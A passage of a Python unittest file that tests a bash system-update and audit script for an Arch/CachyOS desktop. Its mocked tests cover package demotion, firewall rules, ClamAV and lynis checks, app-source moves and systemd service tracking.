"""Regressions for the features borrowed from other dotfile/package managers:
demote instead of -Rdd, protected packages, declared services, unstow of
unticked packages, dead-link pruning, staged niri validation, AUR update
review + source keys, npm/uv tools, pinned installers, config drift, DMS
owner, login checklist, disk space."""
import json
import shutil
import tempfile
import os
import re
from pathlib import Path
import subprocess
import sys
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))
from test_sysup import FixtureCase  # noqa: E402


class ExtrasCase(FixtureCase):
    def link(self, *names):
        for name in names:
            f = self.bin / name
            if f.exists() or f.is_symlink():
                f.unlink()
            f.symlink_to(Path("/usr/bin") / name)

    def calls(self):
        f = Path(self.env["CALLS"])
        return f.read_text() if f.exists() else ""

    def recorder(self, name, extra=""):
        """Mock that records its argv and then runs `extra` (bash)."""
        self.mock(name, f'printf "%s\\n" "$(basename "$0") $*" >> "$CALLS"\n{extra}\nexit 0')


class PackageRemovalTests(ExtrasCase):
    def test_protected_names(self):
        r = self.shell('''
for p in linux linux-cachyos linux-surface-headers linux-firmware-amdgpu amd-ucode limine \
         glibc pacman archlinux-keyring cachyos-v3-mirrorlist; do
    _is_protected "$p" || echo "UNPROTECTED $p"
done
for p in vectorcraft cachyos-gaming-applications xorg-server wine ghostty; do
    _is_protected "$p" && echo "PROTECTED $p"
done
true''')
        self.assertEqual(r.stdout.strip(), "", r.stdout + r.stderr)

    def test_demote_removes_only_new_orphans_and_skips_protected(self):
        # already-dep: demoted on an earlier run, so no repeat warning every run.
        self.plan("paru-demote.list", "obs\nyad\nkicad\nlinux\nabsent\nalready-dep\n")
        self.mock("pacman", '''
printf "%s\\n" "pacman $*" >> "$CALLS"
case "$*" in
  "-Qqe absent"|"-Qqe already-dep") exit 1 ;;
  -Qqe*) echo "$2"; exit 0 ;;
  -Qdtq) echo obs; echo unrelated-orphan ;;
  -Qdttq) echo obs; echo yad; echo unrelated-orphan ;;   # yad: optional for another package
  "-Qi kicad") echo "Required By     : kicad-library" ;;
  "-Qq -- kicad") echo kicad ;;
esac
exit 0''')
        self.mock("sudo", '"$@"')
        r = self.shell('_demote_packages; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = self.calls()
        self.assertIn("pacman -D --asdeps obs yad kicad\n", calls)
        self.assertIn("pacman -Rns --noconfirm obs yad\n", calls)
        self.assertNotIn("unrelated-orphan", calls.replace("-Qdtq", ""))
        self.assertNotIn("-Rdd", calls)
        self.assertIn("protected, not removed: linux", r.stdout)
        self.assertIn("still required by: kicad-library", r.stdout)

    def test_orphan_removal_skips_protected(self):
        self.mock("paru", 'echo linux-firmware-nfp; echo libfoo')
        self.mock("pacman", 'printf "%s\\n" "pacman $*" >> "$CALLS"')
        self.mock("sudo", '"$@"')
        self.plan("listed-packages.list", "")
        r = self.shell('AUDIT_ORPHAN_REMOVAL=true; check_foreign_orphans')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("pacman -Rns --noconfirm -- libfoo\n", self.calls())
        self.assertIn("protected orphan kept: linux-firmware-nfp", r.stdout)


class FirewallTests(ExtrasCase):
    """[ufw].allow → ufw-allow.list → one `ufw allow` per rule, words split."""

    def test_rules_are_allowed_word_split(self):
        self.recorder("ufw")
        self.recorder("sudo", '"$@"')
        self.plan("ufw-allow.list", "2234/tcp\nfrom 192.168.1.0/24 to any port 22\n")
        r = self.shell('ufw_allow; echo FAILED=$_FAILED')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("FAILED=0", r.stdout)
        self.assertIn("ufw allow 2234/tcp\n", self.calls())
        self.assertIn("ufw allow from 192.168.1.0/24 to any port 22\n", self.calls())

    def test_the_row_names_the_app(self):
        self.mock("ufw", 'printf "%s\\n" "ufw $*" >> "$CALLS"; echo "Skipping adding existing rule"')
        self.mock("sudo", '"$@"')
        self.plan("ufw-allow.list", "2234/tcp comment Nicotine+\n")
        r = self.shell('ufw_allow; _ok_flush')
        self.assertIn("firewall already allows: 2234/tcp (Nicotine+)", re.sub(r"\x1b\[[0-9;]*m", "", r.stdout), r.stderr)
        self.assertIn("ufw allow 2234/tcp comment Nicotine+\n", self.calls())

    def test_failed_rule_is_recorded_and_others_still_run(self):
        self.mock("ufw", '[[ "$2" == bad ]] && exit 1; printf "%s\\n" "ufw $*" >> "$CALLS"')
        self.mock("sudo", '"$@"')  # recorder() always exits 0
        self.plan("ufw-allow.list", "bad\n2234/tcp\n")
        r = self.shell('ufw_allow; echo FAILED=$_FAILED')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("FAILED=1", r.stdout)
        self.assertIn("ufw allow 2234/tcp", self.calls())

    def test_no_rules_or_no_ufw_does_nothing(self):
        self.recorder("sudo", '"$@"')
        self.plan("ufw-allow.list", "")
        r = self.shell('ufw_allow')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.plan("ufw-allow.list", "2234/tcp\n")
        r = self.shell('ufw_allow')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("ufw", self.calls() if Path(self.env["CALLS"]).exists() else "")


class SecurityToolTests(ExtrasCase):
    def setUp(self):
        super().setUp()
        self.mock("timeout", 'shift; "$@"')

    def test_arch_audit_warns_only_on_fixable_advisories(self):
        self.mock("arch-audit", 'case "$*" in *"-u -q -q"*) echo zlib ;;'
                                ' *-u*) echo "zlib High risk, fixed in 1.3-2 (arbitrary code execution)" ;;'
                                ' *"-q -q"*) printf "zlib\\nlibxml2\\npam\\n" ;; esac')
        r = self.shell("check_arch_audit; printf '%s\\n' \"${WARNINGS[@]}\"")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("security fix pending — zlib High risk, fixed in 1.3-2", r.stdout)
        self.assertIn("2 package(s) with advisories not fixed upstream yet", r.stdout)

    def test_arch_audit_clean_and_offline(self):
        self.mock("arch-audit", "exit 0")
        self.assertIn("no pending security fixes", self.shell("check_arch_audit").stdout)
        self.mock("arch-audit", "exit 1")
        r = self.shell("check_arch_audit")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("could not read the Arch security tracker", r.stdout)


class MalwareScanTests(ExtrasCase):
    def scan(self, clamscan):
        d = self.root / "dl"
        d.mkdir(exist_ok=True)
        self.env["SYSUP_SCAN_DIRS"] = f"{d} {self.root}/missing"
        for tool in ("nice", "ionice"):
            self.mock(tool, 'while [[ "$1" == -* ]]; do shift 2; done; "$@"')
        for tool in ("touch", "date"):
            self.mock(tool, f'exec /usr/bin/{tool} "$@"')
        self.mock("clamscan", f'echo "clamscan $*" >> "$CALLS"; {clamscan}')
        return self.shell("check_malware_scan; echo STAMP=$( [[ -f $STAMP_DIR/clamscan ]] && echo y )")

    def test_hit_warns_and_scan_runs_weekly(self):
        r = self.scan('echo "$5/x.exe: Win.Trojan.Agent FOUND"; exit 1')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("ClamAV: 1 infected file(s)", r.stdout)
        self.assertIn(f"-r -i --no-summary {self.root}/dl\n", Path(self.env["CALLS"]).read_text())
        self.assertIn("STAMP=y", r.stdout)
        r = self.shell("check_malware_scan")   # stamped: not again within 6 days
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("clamscan"), 1)

    def test_unreadable_file_still_stamps(self):
        """clamscan exits 2 on one unreadable file: without the stamp every audit rescanned."""
        r = self.scan('echo "LibClamAV Warning: Can\'t open file /x/secret: Permission denied"; exit 2')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("could not be read", r.stdout)
        self.assertIn("STAMP=y", r.stdout)

    def test_broken_database_does_not_stamp(self):
        r = self.scan('echo "LibClamAV Error: cli_loaddb(): Malformed database"; exit 2')
        self.assertIn("ClamAV scan failed", r.stdout)
        self.assertIn("STAMP=\n", r.stdout)

    def test_missing_signatures_wait_without_stamp(self):
        r = self.scan('echo "LibClamAV Error: cli_loaddbdir(): No supported database files found"; exit 2')
        self.assertIn("no signatures yet", r.stdout)
        self.assertIn("STAMP=\n", r.stdout)


class AppSourcesTests(ExtrasCase):
    def report(self, hub):
        self.mock("pacman", 'case "$1" in\n'
                  '-Qm) printf "dux-edit-bin 2.2-1\\nwhatsie 6.3-1\\nalvr-bin 20-1\\n" ;;\n'
                  '-Sl) printf "cachyos dux-edit 2.1-1\\nextra spotifyd 0.4-1\\nextra vlc 3-1\\n" ;;\nesac')
        self.mock("flatpak", 'case "$1" in\n'
                  'list) printf "org.videolan.VLC\\tVLC\\t3\\ncom.spotify.Client\\tSpotify\\t1\\n" ;;\n'
                  f'remote-ls) {hub} ;;\nesac')
        r = self.shell("report_app_sources; printf 'W:%s\\n' \"${WARNINGS[@]}\"")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return [l for l in r.stdout.splitlines() if l.startswith("W:")]

    def test_safer_sources_are_named(self):
        # 2026-12-24, user: pacman repo before Flathub before AUR; the versions show a downgrade.
        found = self.report('printf "com.ktechpit.whatsie\\tWhatsie\\t6.3.0\\ndev.x.edit\\tDux Edit\\t9\\n"')
        self.assertEqual(len(found), 3, found)
        self.assertIn("dux-edit-bin 2.2-1 (AUR) is also in cachyos: dux-edit 2.1-1", found[0])
        self.assertIn("whatsie 6.3-1 (AUR) is also in Flathub: com.ktechpit.whatsie 6.3.0", found[1])
        self.assertIn("org.videolan.VLC 3 (flatpak) is also in extra: vlc 3-1", found[2])

    def test_offline_still_compares_the_repos(self):
        found = self.report("exit 1")
        self.assertIn("no answer from Flathub", found[0])
        self.assertEqual(len(found), 3, found)

    MOVES = ("_APP_MOVES=($'paru\\tdux-edit-bin\\tparu\\tdux-edit\\tE to R\\tAUR 2\\tcachyos 1' $'paru\\twhatsie\\tparu\\twhatsie-r\\tW to P\\tAUR 6\\textra 5' $'paru\\twhatsie\\tflatpak\\tcom.x.whatsie\\tW to F\\tAUR 6\\t6.3')\n"
             "WARNINGS=('app sources: dux-edit-bin 1 x' 'app sources: whatsie 1 x')\n"
             "_ask() { echo ASKED; }; _review_timer() { :; }; _sudo_ask() { echo PASSWORD; ${PW:-true}; }; _sudo_run_grant() { echo GRANT; _SUDO_RUN_GRANTED=true; }; _sudo_run_revoke() { :; }; fzf() { cat >/dev/null; local p; for p in $PICK; do _moves_set \"$f\" \"$p\" next; done; }; _py() { echo \"py $*\" >> \"$CALLS\"; echo apps/a.toml; }\n"
             "_uninstall_apps() { echo \"uninstall $*\" >> \"$CALLS\"; : > \"$HOME/gone\"; }\n"
             "_install_list() { echo \"install $(cat \"$1\")\" >> \"$CALLS\"; : > \"$HOME/new\"; }\n"
             "_pkg_has() { case $1 in dux-edit) [[ -e $HOME/new ]] ;; dux-edit-bin) [[ ! -e $HOME/new ]] ;; *) [[ ! -e $HOME/gone ]] ;; esac; }\n")
    SHOW = " || echo RC=$?; printf 'W:%s\\n' \"${WARNINGS[@]}\"; printf 'R:%s\\n' \"${_RESULT_NAMES[@]/%/ }${_RESULT_STATES[*]} ${_RESULT_NOTES[*]}\""

    def test_marked_apps_move_and_show_in_the_report(self):
        # 2026-12-24, user: App sources offers the move, the Report at the end names it.
        self.mock("flatpak", 'echo "flatpak $*" >> "$CALLS"')
        self.mock("fzf", "exit 0")
        self.env["PICK"] = "dux-edit-bin whatsie whatsie"   # whatsie: past the pacman version, to Flathub
        r = self.shell(self.MOVES + "_fix_sources 2" + self.SHOW)
        self.assertEqual(self.calls().splitlines(), [
            "install dux-edit", "py move-app paru dux-edit-bin paru dux-edit",
            "flatpak install --system -y flathub com.x.whatsie", "uninstall paru:whatsie", "py move-app paru whatsie flatpak com.x.whatsie"], r.stdout + r.stderr)
        self.assertEqual((r.stdout.count("PASSWORD"), r.stdout.count("GRANT")), (1, 1))   # once for both apps
        self.assertNotIn("ASKED", r.stdout)   # ticking App sources was the answer
        self.assertIn("moved: E to R", r.stdout)
        self.assertIn("moved: W to F; its settings did not move along", r.stdout)
        self.assertEqual([l for l in r.stdout.splitlines() if l.startswith("W:")],
                         ["W:app sources: package lists changed, commit them: apps/a.toml"])

    def test_failed_install_keeps_the_old_app_and_the_lists(self):
        self.mock("flatpak", "echo nope; exit 1")
        self.mock("fzf", "exit 0")
        self.env["PICK"] = "whatsie whatsie"
        r = self.shell(self.MOVES + "_fix_sources 2" + self.SHOW)
        self.assertIn("com.x.whatsie was not installed, whatsie stays (nope)", r.stdout, r.stderr)
        self.assertNotIn("uninstall", self.calls()); self.assertNotIn("move-app", self.calls())
        self.assertIn("RC=1", r.stdout)

    def test_version_table(self):
        # One row per app, ● = the chosen version; next and prev skip sources that don't have the app.
        rows = "printf 'a-bin\\tnow\\tAUR 2\\textra 1\\t\\tA to P\\t\\nw\\tnow\\tAUR 6\\textra 5\\t6.3\\tW to P\\tW to F\\n' > $HOME/f; GRN=; NC=; "
        def table(steps):
            r = self.shell(rows + steps + " _moves_show $HOME/f")
            self.assertEqual(r.returncode, 0, r.stderr)
            return [l.split("\t") for l in r.stdout.splitlines()]
        t = table("")
        self.assertEqual([x[0] for x in t], ["", "RUN", "a-bin", "w"])
        self.assertEqual(t[2][1].split(), "a-bin ● AUR 2 ○ extra 1 -".split())
        self.assertEqual({t[0][1].index("PACMAN"), t[2][1].index("extra"), t[3][1].index("extra")}, {t[0][1].index("PACMAN")})
        t = table("_moves_set $HOME/f a-bin next; _moves_set $HOME/f w prev;")
        self.assertEqual(t[2][1].split(), "a-bin ○ AUR 2 ● extra 1 -".split())
        self.assertEqual(t[3][1].split(), "w ○ AUR 6 ○ extra 5 ● 6.3".split())
        self.assertIn("W to F | Check that it is the same app. Settings", t[3][2])
        self.assertIn("● AUR 2", table("_moves_set $HOME/f a-bin next; _moves_set $HOME/f a-bin next;")[2][1])
        self.assertIn("● extra 5", table("_moves_set $HOME/f all;")[3][1])
        self.assertIn("● AUR 6", table("_moves_set $HOME/f all; _moves_set $HOME/f all;")[3][1])

    def test_pacman_moves_install_together_even_from_the_skip_list(self):
        # 2026-12-24, user: a chosen move is done, downgrade or not; one install for all of them.
        self.mock("fzf", "exit 0")
        moves = self.MOVES.replace("_APP_MOVES=(", "_APP_MOVES=($'paru\\ta-bin\\tparu\\ta\\tA\\tAUR 2\\textra 1' ")
        self.env["PICK"] = "a-bin dux-edit-bin"
        r = self.shell(moves + "_pkg_has() { case $1 in *-bin) [[ ! -e $HOME/new ]] ;; *) [[ -e $HOME/new ]] ;; esac; }; _fix_sources 3" + self.SHOW)
        self.assertTrue(self.calls().startswith("install a\ndux-edit\n") and self.calls().count("install ") == 1, r.stdout + r.stderr)
        self.assertEqual(self.calls().count("py move-app"), 2)
        self.assertEqual(self.shell('_init_pkg_index() { _SKIPPED_PKGS=([x]=1); _INSTALLED_PKGS=(); }; _protected_conflicts() { :; }; _paru_log() { shift; echo "P $*"; }\n'
                                    'echo x > $HOME/l; _install_list $HOME/l; _INSTALL_ASKED=true _install_list $HOME/l').stdout.count("P -S"), 1)

    def test_system_packages_are_not_offered(self):
        self.mock("pacman", 'case "$1" in -Qm) echo "niri-git 2-1" ;; -Sl) echo "extra niri-bin 1-1" ;; esac')
        self.assertNotIn("is also in", self.shell("_PROTECTED_PKG_RE='^niri'; report_app_sources").stdout)
        self.mock("pacman", 'case "$1" in -Qm) echo "foo-bin 2-1" ;; -Sl) printf "cachyos foo-git 9-1\\nextra foo 1-1\\n" ;; esac')
        self.assertIn("also in extra: foo 1-1", self.shell("report_app_sources").stdout)   # not the -git one

    def test_warning_about_several_items_is_a_table_everywhere(self):
        # 2026-12-24, user: no comma lists. On screen, in the menu's recap and after it; plain text in the online report.
        f = self.root / "recap"
        r = self.shell('_offer_app_review() { :; }; _warn_items "left out" one; _warn_items "left out" one two; '
                       f'SYSUP_RECAP_FILE="{f}"; print_recap; echo ==; unset SYSUP_RECAP_FILE; _menu_recap "{f}"')
        live, recap = r.stdout.split("==\n", 1)
        for shown in (live, recap):
            self.assertIn("left out: one\n", shown, r.stderr)
            self.assertIn("left out:\n        one  two\n", shown)
        self.assertNotIn("\x1f", r.stdout)
        self.assertIn("sed 's/\\x1f/: /; s/\\x1f/, /g'", Path(__file__).parents[1].joinpath("scripts/.local/bin/sysup").read_text())

    def test_password_only_when_needed(self):
        # 2026-12-24, user: App sources may run with or without Upgrade + install.
        self.mock("fzf", "exit 0"); self.mock("flatpak", 'echo "flatpak $*" >> "$CALLS"')
        self.env["PICK"] = "dux-edit-bin"
        r = self.shell(self.MOVES + "_SUDO_RUN_GRANTED=true; _fix_sources 2" + self.SHOW)
        self.assertNotIn("PASSWORD", r.stdout); self.assertIn("install dux-edit", self.calls(), r.stderr)
        Path(self.env["CALLS"]).unlink()
        r = self.shell(self.MOVES + "PW=false; _fix_sources 2" + self.SHOW)
        self.assertIn("RC=1", r.stdout); self.assertEqual(self.calls(), "")   # not entered: nothing moves
        self.env["PICK"] = ""
        self.assertNotIn("PASSWORD", self.shell(self.MOVES + "_fix_sources 2").stdout)   # nothing chosen

    def test_no_key_moves_nothing(self):
        self.mock("fzf", "exit 0")
        r = self.shell(self.MOVES + "fzf() { cat >/dev/null; : > \"$f.timeout\"; return 130; }; _fix_sources 2" + self.SHOW + "; echo gone=$_ASK_GONE")
        self.assertIn("gone=true", r.stdout, r.stderr)
        self.assertIn("RC=1", r.stdout); self.assertEqual(self.calls(), "")

    def test_only_with_its_option(self):
        stub = "_show_plan() { :; }; phase_audit() { :; }; print_recap() { :; }; report_app_sources() { echo RAN; }; _init_runtime; "
        self.assertNotIn("RAN", self.shell(stub + "check").stdout)
        self.assertIn("RAN", self.shell(stub + "APP_SOURCES=true; check").stdout)


class LynisTests(ExtrasCase):
    def test_report_copied_and_warnings_surface(self):
        self.mock("lynis", "exit 0")
        self.mock("sudo", '[[ "$1" == cat ]] && { printf "hardening_index=65\\nwarning[]=PKGS-7322|Vulnerable packages found|x|\\nwarning[]=AUTH-1|Weak thing|x|\\n'
                          'suggestion[]=A|b|-|-|\\nsuggestion[]=C|d|-|-|\\n"; exit 0; }; "${@:1}"')
        self.mock("mkdir", 'exec /usr/bin/mkdir "$@"')
        self.mock("grep", 'exec /usr/bin/grep "$@"')
        r = self.shell("report_lynis; printf '%s\\n' \"${WARNINGS[@]}\"")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("lynis: AUTH-1 Weak thing", r.stdout)
        self.assertNotIn("PKGS-7322", r.stdout)   # arch-audit check covers it
        self.assertIn("hardening index 65/100, 2 suggestion(s)", r.stdout)
        self.assertIn("hardening_index=65", Path(self.shell("echo -n $STAMP_DIR").stdout, "lynis-report.dat").read_text())
        self.assertTrue(Path(self.shell("echo -n $STAMP_DIR").stdout, "lynis.log").exists())


class LynisFailureKeepsReportTests(ExtrasCase):
    def test_failed_audit_keeps_last_report(self):
        self.mock("lynis", "exit 0")
        self.mock("sudo", '[[ "$1" == lynis ]] && exit 1; "$@"')
        self.mock("mkdir", 'exec /usr/bin/mkdir "$@"')
        state = Path(self.shell("echo -n $STAMP_DIR").stdout)
        state.mkdir(parents=True, exist_ok=True)
        (state / "lynis-report.dat").write_text("hardening_index=70\n")
        r = self.shell("report_lynis")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("lynis audit failed", r.stdout)
        self.assertEqual((state / "lynis-report.dat").read_text(), "hardening_index=70\n")
        self.assertFalse((state / "lynis-report.dat.new").exists())


class LynisOnlyFilteredWarningTests(ExtrasCase):
    def test_only_pkgs_7322_raises_no_trap_inside_the_loop(self):
        # 2026-11-24: grep -v matched nothing → ERR trap ran in the process substitution
        # and its recap came back as "lynis:" warnings.
        self.mock("lynis", "exit 0")
        self.mock("sudo", '[[ "$1" == cat ]] && { printf "hardening_index=71\\nwarning[]=PKGS-7322|Vulnerable|x|\\n"; exit 0; }; "$@"')
        for tool in ("mkdir", "grep", "sed"):
            self.mock(tool, f'exec /usr/bin/{tool} "$@"')
        r = self.shell("set -E; trap 'echo TRAPPED' ERR; report_lynis; printf 'W:%s\\n' \"${WARNINGS[@]}\"")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("TRAPPED", r.stdout)
        self.assertNotIn("W:lynis", r.stdout)
        self.assertIn("hardening index 71/100", r.stdout)


class HardeningTests(ExtrasCase):
    def test_fake_joystick_rule_written_once_and_udev_reloaded(self):
        etc = self.root / "etc"
        self.env["SYSUP_ETC"] = str(etc)
        self.mock("sudo", '"$@"')
        self.mock("udevadm", 'echo "udevadm $*" >> "$CALLS"')
        self.link("cmp")
        self.mock("rm", 'exec /usr/bin/rm "$@"')
        self.plan("not-joysticks.list", "26CE:01a2\n")
        r = self.shell("_fake_joysticks_off")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        f = etc / "udev/rules.d/71-dots-not-joysticks.rules"
        self.assertIn('ATTRS{idVendor}=="26ce", ATTRS{idProduct}=="01a2", ENV{ID_INPUT_JOYSTICK}=""', f.read_text())
        self.assertIn("udevadm control --reload-rules", Path(self.env["CALLS"]).read_text())
        Path(self.env["CALLS"]).unlink()
        r = self.shell("_fake_joysticks_off")
        self.assertFalse(Path(self.env["CALLS"]).exists(), r.stdout)
        # A machine without the device: nothing listed, the rule goes (was written on every PC until 2026-12-15).
        self.plan("not-joysticks.list", "")
        r = self.shell("_fake_joysticks_off")
        self.assertFalse(f.exists(), r.stdout + r.stderr)

    def test_user_owned_greetd_config_goes_back_to_root(self):
        # DMS's autologin toggle mv's its temp file into place: viridjan-owned, 0600.
        etc = self.root / "etc"
        (etc / "greetd").mkdir(parents=True)
        (etc / "greetd/config.toml").write_text("[initial_session]\n")
        self.env["SYSUP_ETC"] = str(etc)
        self.mock("sudo", 'echo "sudo $*" >> "$CALLS"')
        r = self.shell("_greetd_config_owner")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn(f"sudo chown root:root {etc}/greetd/config.toml", calls)
        self.assertIn(f"sudo chmod 644 {etc}/greetd/config.toml", calls)



class ServiceTests(ExtrasCase):
    def test_failed_enable_is_not_recorded_as_managed(self):
        self.plan("systemd-enable.list", "cups\n")
        self.plan("systemd-user.list", "mpd\n")
        r = self.shell('enable_services; echo FAILED=$_FAILED')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("FAILED=1", r.stdout)
        self.assertEqual((self.home / ".state/dots/managed-units").read_text(), "")

    def test_failed_disable_is_retained_until_retry_succeeds(self):
        self.plan("systemd-enable.list", "")
        self.plan("systemd-user.list", "")
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        managed = state / "managed-units"
        managed.write_text("system cups\nuser mpd\ngone-unit x\n".replace("gone-unit x", "system gone"))
        # units exist (cat ok) but disable fails; "gone" is not installed any more
        self.mock("systemctl", 'for a; do [ "$a" = gone ] && exit 1; done; for a; do [ "$a" = cat ] && exit 0; done; exit 1')
        self.mock("sudo", '"$@"')
        r = self.shell('enable_services; echo FAILED=$_FAILED')
        self.assertIn("forgotten: gone", r.stdout)
        self.assertIn("FAILED=1", r.stdout)
        self.assertEqual(managed.read_text(), "system cups\nuser mpd\n")
        self.recorder("systemctl")
        self.recorder("sudo", '"$@"')
        r = self.shell("enable_services")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(managed.read_text(), "")
        self.assertIn("sudo systemctl disable cups", self.calls())
        self.assertIn("systemctl --user disable mpd", self.calls())

    def test_enabled_but_failed_start_stays_managed(self):
        # enable --now: unit gets enabled, start fails. Must stay tracked so
        # dropping it from the plan later disables it.
        self.mock("sudo", '"$@"')
        self.mock("systemctl", '''
printf "%s\\n" "systemctl $*" >> "$CALLS"
case "$*" in
  *"enable --now"*) exit 1 ;;
  *is-enabled*) exit 0 ;;
  *is-active*) exit 1 ;;
esac
exit 0''')
        self.plan("systemd-enable.list", "cups\n")
        self.plan("systemd-user.list", "mpd\n")
        r = self.shell('enable_services; echo FAILED=$_FAILED')
        self.assertIn("FAILED=1", r.stdout, r.stderr)
        managed = self.home / ".state/dots/managed-units"
        self.assertEqual(managed.read_text(), "system cups\nuser mpd\n")
        self.plan("systemd-enable.list", "")
        self.plan("systemd-user.list", "")
        r = self.shell("enable_services")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("systemctl disable cups", self.calls())
        self.assertIn("systemctl --user disable mpd", self.calls())
        self.assertEqual(managed.read_text(), "")

    def test_enabled_and_running_units_are_not_listed(self):
        # 2026-12-19: every --update runs enable_services; units already on are not enabled again.
        self.recorder("systemctl")
        self.recorder("sudo", '"$@"')
        self.plan("systemd-enable.list", "cups\n")
        self.plan("systemd-user.list", "mpd\n")
        r = self.shell("enable_services; _ok_flush")
        self.assertNotIn("enable --now", self.calls())
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("cups", r.stdout)
        self.assertNotIn("mpd", r.stdout)
        self.assertEqual((self.home / ".state/dots/managed-units").read_text(), "system cups\nuser mpd\n")

    def test_enables_lists_and_disables_dropped_units_after_first_run(self):
        self.recorder("systemctl", 'case "$*" in *is-enabled*) exit 1;; esac')
        self.recorder("sudo", '"$@"')
        self.plan("systemd-enable.list", "cups\nbluetooth\n")
        self.plan("systemd-user.list", "mpd\n")
        r = self.shell("enable_services")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = self.calls()
        self.assertIn("systemctl enable --now cups", calls)
        self.assertIn("sudo systemctl enable --now cups", calls)
        self.assertIn("systemctl --user enable --now mpd", calls)
        self.assertNotIn("disable", calls)
        Path(self.env["CALLS"]).unlink()
        self.plan("systemd-enable.list", "bluetooth\n")
        self.plan("systemd-user.list", "")
        r = self.shell("enable_services")
        calls = self.calls()
        self.assertIn("systemctl disable cups", calls)
        self.assertIn("systemctl --user disable mpd", calls)
        self.assertNotIn("disable bluetooth", calls)

    def test_missing_lists_disable_nothing(self):
        self.recorder("systemctl")
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        (state / "managed-units").write_text("system cups\n")
        r = self.shell("enable_services; echo FAILED=$_FAILED")
        self.assertIn("FAILED=1", r.stdout)
        self.assertNotIn("disable", self.calls())


class SetupResultTests(ExtrasCase):
    def test_failed_keyboard_setup_never_emits_success(self):
        self.env["SYSUP_RESULT_FILE"] = str(self.root / "results")
        r = self.shell('''
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=keyboard
phase_configure
echo FAILED=$_FAILED
''')
        self.assertEqual(r.returncode, 0, r.stderr)
        results = (self.root / "results").read_text()
        self.assertIn("action:keyboard\tfail", results)
        self.assertNotIn("action:keyboard\tok", results)
        self.assertIn("FAILED=1", r.stdout)

    def test_failed_installer_fails_action_and_recap(self):
        self.env["SYSUP_RESULT_FILE"] = str(self.root / "results")
        self.mock("ollama", "exit 1")
        self.plan("ollama-models.list", "some-model\n")
        r = self.shell('''
SYSUP_FEATURES=ollama-model
CONFIGURE_PROMPTED=true
CONFIGURE_ITEMS=$'ollama\nfish'
phase_configure
print_recap
''')
        self.assertNotEqual(r.returncode, 0, r.stdout)
        results = (self.root / "results").read_text()
        self.assertIn("action:ollama\tfail", results)
        # fish missing = intentional skip, not contaminated by the ollama failure
        self.assertIn("action:fish\tskip", results)

    def test_successful_setup_records_ok(self):
        self.env["SYSUP_RESULT_FILE"] = str(self.root / "results")
        r = self.shell('setup_x() { :; }; _act ollama setup_x')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("action:ollama\tok", (self.root / "results").read_text())

    def _flatpak_install(self, install_rc, update_rc):
        self.plan("flatpak-install.list", "org.example.App\n")
        self.plan("paru-install.list", "")
        self.mock("paru", "exit 0")
        self.mock("flatpak", f'''
case "$1" in info) exit 1 ;; install) exit {install_rc} ;; update) exit {update_rc} ;; esac
exit 0''')
        return self.shell('''
_remove_conflicts() { :; }; _demote_packages() { :; }; _check_disk_space() { :; }
_review_aur_updates() { :; }; _estimate_aur_builds() { :; }; _syuu() { :; }
_install_list() { :; }; install_user_tools() { :; }; clean_caches() { :; }
install_all
print_recap
''')

    def test_flatpak_install_failure_fails_recap(self):
        r = self._flatpak_install(1, 0)
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("org.example.App", r.stdout)
        self.assertIn("Installing flatpak apps: finished, 1 failed", r.stdout)

    def test_flatpak_update_failure_fails_recap(self):
        r = self._flatpak_install(0, 1)
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_flatpak_success_passes_recap(self):
        r = self._flatpak_install(0, 0)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("Installing flatpak apps: 1 installed, 0 already there", r.stdout)

    def test_warning_only_setup_is_not_stamped_done(self):
        self.env["SYSUP_RESULT_FILE"] = str(self.root / "results")
        r = self.shell('_act fish setup_fish')
        self.assertEqual(r.returncode, 0, r.stderr)
        results = (self.root / "results").read_text()
        self.assertNotIn("action:fish\tok", results)
        self.assertIn("action:fish\tskip", results)

    def test_installed_tide_is_not_refetched(self):
        # GitHub API outage (504) made every run warn although tide was there.
        self.recorder("fish", 'case "$*" in *"fisher install"*) exit 1;; esac')
        r = self.shell('setup_fish; printf "%s\\n" "${WARNINGS[@]}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("fisher install", self.calls())
        self.assertNotIn("tide install failed", r.stdout)

    def test_verbose_pkg_lists_enabled_before_every_upgrade(self):
        # Machines optimized before 2026-11-14 had it OFF; optimize never runs again there.
        conf = self.root / "pacman.conf"
        conf.write_text("[options]\nColor\n")
        script = self.root / "sysup"
        script.write_text(Path(self.env["SCRIPT"]).read_text().replace("/etc/pacman.conf", str(conf)))
        self.env["SCRIPT"] = str(script)
        stubs = "".join(f"{n}() {{ :; }}\n" for n in (
            "_remove_conflicts", "_demote_packages", "_check_disk_space", "_review_aur_updates",
